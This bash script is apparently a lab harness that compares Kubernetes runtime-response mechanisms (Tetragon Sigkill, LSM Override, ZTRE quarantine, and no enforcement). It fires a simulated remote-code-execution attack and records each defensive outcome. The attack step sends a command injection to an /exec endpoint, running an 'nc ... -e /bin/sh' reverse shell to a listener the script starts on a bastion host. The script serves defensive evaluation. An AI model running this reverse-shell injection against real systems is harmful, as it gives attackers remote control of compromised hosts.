#!/usr/bin/env bash
# ==============================================================================
# ZTRE Comparison Experiment: response mechanism vs outcome
#
# Runs the same outsider RCE -> reverse shell scenario (HTTP /exec on
# vulnerable-web, as in scenario 1) against four response arms and records the
# defensive outcome of each trial:
#
#   control   no enforcement                         (namespace ztre-cmp)
#   sigkill   Tetragon kprobe tcp_connect + Sigkill  (namespace ztre-cmp)
#   override  Tetragon LSM socket_connect + Override (namespace ztre-cmp)
#   ztre      ZTRE contextual network quarantine     (namespace ztre-test)
#
# Per trial: attacker connection established?, attacker session socket still
# present (forensic artifact), pod restarts / PID 1 unchanged, service HTTP
# status, time until egress (target -> database) is actually dropped (polled up
# to ISOLATE_CAP_S), residual ingress (probe -> target), and for ZTRE the time
# until the quarantine label appears.
#
# Prerequisites (see deploy/comparison/): ztre-cmp workload applied, ztre-cmp in
# the agent's exclude_namespaces, no comparison TracingPolicy left applied.
#
# Usage: comparison_experiment.sh [trials_per_arm] [arms...]
#        default: 5 trials, arms "control sigkill override ztre"
# Output: evidence/comparison/<timestamp>/{trials.jsonl,summary.json,trial-*.log}
# ==============================================================================
set -uo pipefail

TRIALS=${1:-5}
shift || true
ARMS=${*:-control sigkill override ztre}

WORKER_IP=${WORKER_IP:-10.91.128.11}
BASTION_IP=${BASTION_IP:-10.91.128.10}
LISTEN_PORT=${LISTEN_PORT:-4444}
OBSERVE_S=30
ISOLATE_CAP_S=${ISOLATE_CAP_S:-60}
# /proc/net/tcp remote address of the listener (little-endian IPv4 hex : port hex)
SESSION_HEX=$(python3 -c 'import socket,sys; print(socket.inet_aton(sys.argv[1])[::-1].hex().upper()+":%04X"%int(sys.argv[2]))' "${BASTION_IP}" "${LISTEN_PORT}")
CMP_NS=ztre-cmp
ZTRE_NS=ztre-test
DB_TARGET="database.ztre-test.svc.cluster.local:5432"

RUN_ID=$(date +%Y%m%d-%H%M%S)
OUT="evidence/comparison/${RUN_ID}"
mkdir -p "$OUT"
: > "$OUT/trials.jsonl"
now_ms() { date +%s%3N; }
say() { echo "[$(date -Iseconds)] $*" | tee -a "$OUT/run.log"; }

arm_ns()       { [ "$1" = "ztre" ] && echo "$ZTRE_NS" || echo "$CMP_NS"; }
arm_nodeport() { [ "$1" = "ztre" ] && echo 30080 || echo 30081; }
arm_policy()   {
    case "$1" in
        sigkill)  echo deploy/comparison/tetragon-sigkill.yaml ;;
        override) echo deploy/comparison/tetragon-override.yaml ;;
        *)        echo "" ;;
    esac
}

# Probe pod for ingress checks (lives in ztre-cmp, which ZTRE ignores).
ensure_probe() {
    kubectl get pod cmp-probe -n "$CMP_NS" >/dev/null 2>&1 || \
        kubectl run cmp-probe -n "$CMP_NS" --image=alpine --restart=Always -- sleep infinity >/dev/null
    kubectl wait --for=condition=Ready pod/cmp-probe -n "$CMP_NS" --timeout=90s >/dev/null
}

fresh_target() {
    kubectl get pods -n "$1" -l app=vulnerable-web -o json | python3 -c '
import json, sys
pods = [p for p in json.load(sys.stdin)["items"]
        if p["status"].get("phase") == "Running"
        and not p["metadata"].get("deletionTimestamp")
        and p["metadata"].get("labels", {}).get("ztre/quarantine") != "true"
        and all(c.get("ready") for c in p["status"].get("containerStatuses", []))]
pods.sort(key=lambda p: p["metadata"]["creationTimestamp"])
print(pods[-1]["metadata"]["name"] if pods else "")'
}

wait_target() {
    local ns=$1 pod="" i
    for i in $(seq 1 60); do
        pod=$(fresh_target "$ns")
        [ -n "$pod" ] && { echo "$pod"; return 0; }
        sleep 2
    done
    return 1
}

# Listener on the bastion: records whether (and when) the attacker connected.
start_listener() {
    python3 - "$LISTEN_PORT" "$1" "$((ISOLATE_CAP_S + 10))" <<'PY' &
import json, socket, sys, time
port, out, secs = int(sys.argv[1]), sys.argv[2], float(sys.argv[3])
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", port)); s.listen(1); s.settimeout(secs)
res = {"connected": False, "accept_ms": None}
json.dump(res, open(out, "w"))
try:
    conn, _ = s.accept()
    res = {"connected": True, "accept_ms": int(time.time() * 1000)}
    json.dump(res, open(out, "w"))   # record immediately; the runner may stop us later
    conn.settimeout(secs)
    try:
        conn.recv(1)
    except Exception:
        pass
    conn.close()
except socket.timeout:
    pass
finally:
    s.close()
    json.dump(res, open(out, "w"))
PY
    LISTENER_PID=$!
    sleep 0.5
}

run_trial() {
    local arm=$1 n=$2 ns port pod pod_ip pid1_before t0 label_ms="None" i lbl
    ns=$(arm_ns "$arm"); port=$(arm_nodeport "$arm")
    if ! pod=$(wait_target "$ns"); then
        say "[$arm #$n] no Running target pod"; return
    fi
    pod_ip=$(kubectl get pod "$pod" -n "$ns" -o jsonpath='{.status.podIP}')
    pid1_before=$(kubectl exec -n "$ns" "$pod" -- cat /proc/1/stat 2>/dev/null | awk '{print $1":"$22}')
    say "[$arm #$n] target $pod ($pod_ip)"

    local lfile="$OUT/listener-${arm}-${n}.json"
    start_listener "$lfile"

    t0=$(now_ms)
    curl -s -o /dev/null --max-time 25 -G "http://${WORKER_IP}:${port}/exec" \
        --data-urlencode "cmd=nc ${BASTION_IP} ${LISTEN_PORT} -e /bin/sh" &
    local curl_pid=$!

    if [ "$arm" = "ztre" ]; then
        for i in $(seq 1 120); do
            lbl=$(kubectl get pod "$pod" -n "$ns" -o jsonpath='{.metadata.labels.ztre/quarantine}' 2>/dev/null)
            [ "$lbl" = "true" ] && { label_ms=$(( $(now_ms) - t0 )); break; }
            sleep 0.25
        done
    fi

    sleep 5
    # Attacker session = a socket in the pod still connected to the listener.
    # (nc -e replaces itself with /bin/sh, so process names are unreliable.)
    local sess
    sess=$(kubectl exec -n "$ns" "$pod" -- cat /proc/net/tcp 2>/dev/null | grep -ic "$SESSION_HEX" | head -1 | tr -dc '0-9')

    # Poll residual egress (target -> database) until it is dropped or the cap passes.
    # Outcome: reachable | dropped (network cut) | denied (EPERM) | killed (SIGKILL)
    local egress="" blocked_ms="None" outcome="reachable" t
    while :; do
        t=$(( $(now_ms) - t0 ))
        [ "$t" -ge $(( ISOLATE_CAP_S * 1000 )) ] && break
        egress=$(kubectl exec -n "$ns" "$pod" -- sh -c "timeout 3 wget -q -O /dev/null -T 2 http://${DB_TARGET} 2>&1; echo rc=\$?" 2>/dev/null | tr '\n' ' ')
        case "$egress" in
            *rc=143*|*rc=124*|*"timed out"*) outcome=dropped; blocked_ms=$(( $(now_ms) - t0 )); break ;;
            *"not permitted"*)               outcome=denied; break ;;
            *rc=137*|*Killed*)               outcome=killed; break ;;
        esac
        sleep 1
    done

    local ingress http restarts phase pid1_after
    ingress=$(kubectl exec -n "$CMP_NS" cmp-probe -- sh -c "timeout 6 wget -q -O /dev/null -T 5 http://${pod_ip}:8080/healthz && echo open || echo blocked" 2>/dev/null | tail -1)
    http=$(curl -s -o /dev/null -w '%{http_code}' --max-time 5 "http://${WORKER_IP}:${port}/healthz")
    restarts=$(kubectl get pod "$pod" -n "$ns" -o jsonpath='{.status.containerStatuses[0].restartCount}' 2>/dev/null)
    phase=$(kubectl get pod "$pod" -n "$ns" -o jsonpath='{.status.phase}' 2>/dev/null)
    pid1_after=$(kubectl exec -n "$ns" "$pod" -- cat /proc/1/stat 2>/dev/null | awk '{print $1":"$22}')

    kill "$LISTENER_PID" "$curl_pid" 2>/dev/null; wait "$LISTENER_PID" "$curl_pid" 2>/dev/null

    python3 - "$lfile" "$OUT/trials.jsonl" <<EOF
import json, sys
l = json.load(open(sys.argv[1]))
raw = """${egress}"""
rec = {
    "arm": "${arm}", "trial": ${n}, "pod": "${pod}",
    "attacker_connected": l["connected"],
    "attacker_connect_ms": (l["accept_ms"] - ${t0}) if l["connected"] else None,
    "quarantine_label_ms": ${label_ms},
    "attacker_session_socket_present": int("${sess}" or 0) > 0,
    "pod_phase": "${phase}", "restarts": int("${restarts}" or -1),
    "pid1_unchanged": "${pid1_before}" != "" and "${pid1_before}" == "${pid1_after}",
    "service_http_after": "${http}",
    "egress_blocked_ms": ${blocked_ms},
    "egress_outcome": "${outcome}", "egress_raw": raw.strip(),
    "residual_egress_to_db": "${outcome}" == "reachable",
    "residual_ingress": "${ingress}" == "open",
}
open(sys.argv[2], "a").write(json.dumps(rec) + "\n")
print(json.dumps(rec))
EOF

    # Retire the target so the next trial starts on a fresh pod.
    kubectl delete pod "$pod" -n "$ns" --wait=false >/dev/null 2>&1
}

say "comparison ${RUN_ID}: arms=[${ARMS}] trials=${TRIALS}"
kubectl apply -f deploy/comparison/workload.yaml >/dev/null
kubectl rollout status deployment/vulnerable-web -n "$CMP_NS" --timeout=120s >/dev/null
ensure_probe

for arm in $ARMS; do
    policy=$(arm_policy "$arm")
    if [ -n "$policy" ]; then
        kubectl apply -f "$policy" >/dev/null
        say "[$arm] applied $(basename "$policy"); waiting for Tetragon to load it"
        sleep 10
    fi
    for n in $(seq 1 "$TRIALS"); do
        run_trial "$arm" "$n" 2>&1 | tee -a "$OUT/trial-${arm}-${n}.log"
    done
    [ -n "$policy" ] && kubectl delete -f "$policy" --ignore-not-found >/dev/null
done

python3 - "$OUT/trials.jsonl" "$OUT/summary.json" <<'EOF'
import json, sys, statistics as st
rows = [json.loads(l) for l in open(sys.argv[1]) if l.strip()]
summary = {}
for arm in dict.fromkeys(r["arm"] for r in rows):
    rs = [r for r in rows if r["arm"] == arm]
    pct = lambda k: round(100 * sum(bool(r[k]) for r in rs) / len(rs), 1)
    lab = [r["quarantine_label_ms"] for r in rs if r["quarantine_label_ms"] is not None]
    bl = [r["egress_blocked_ms"] for r in rs if r["egress_blocked_ms"] is not None]
    summary[arm] = {
        "trials": len(rs),
        "attacker_connected_pct": pct("attacker_connected"),
        "attacker_session_present_pct": pct("attacker_session_socket_present"),
        "pid1_unchanged_pct": pct("pid1_unchanged"),
        "zero_restart_pct": round(100 * sum(r["restarts"] == 0 for r in rs) / len(rs), 1),
        "service_http_200_pct": round(100 * sum(r["service_http_after"] == "200" for r in rs) / len(rs), 1),
        "residual_egress_pct": pct("residual_egress_to_db"),
        "residual_ingress_pct": pct("residual_ingress"),
        "quarantine_label_ms_median": st.median(lab) if lab else None,
        "egress_blocked_ms_median": st.median(bl) if bl else None,
        "egress_blocked_within_cap_pct": round(100 * len(bl) / len(rs), 1),
        "egress_outcomes": {o: sum(r["egress_outcome"] == o for r in rs) for o in ("reachable", "dropped", "denied", "killed")},
    }
json.dump(summary, open(sys.argv[2], "w"), indent=2)
print(json.dumps(summary, indent=2))
EOF
say "evidence: $OUT"
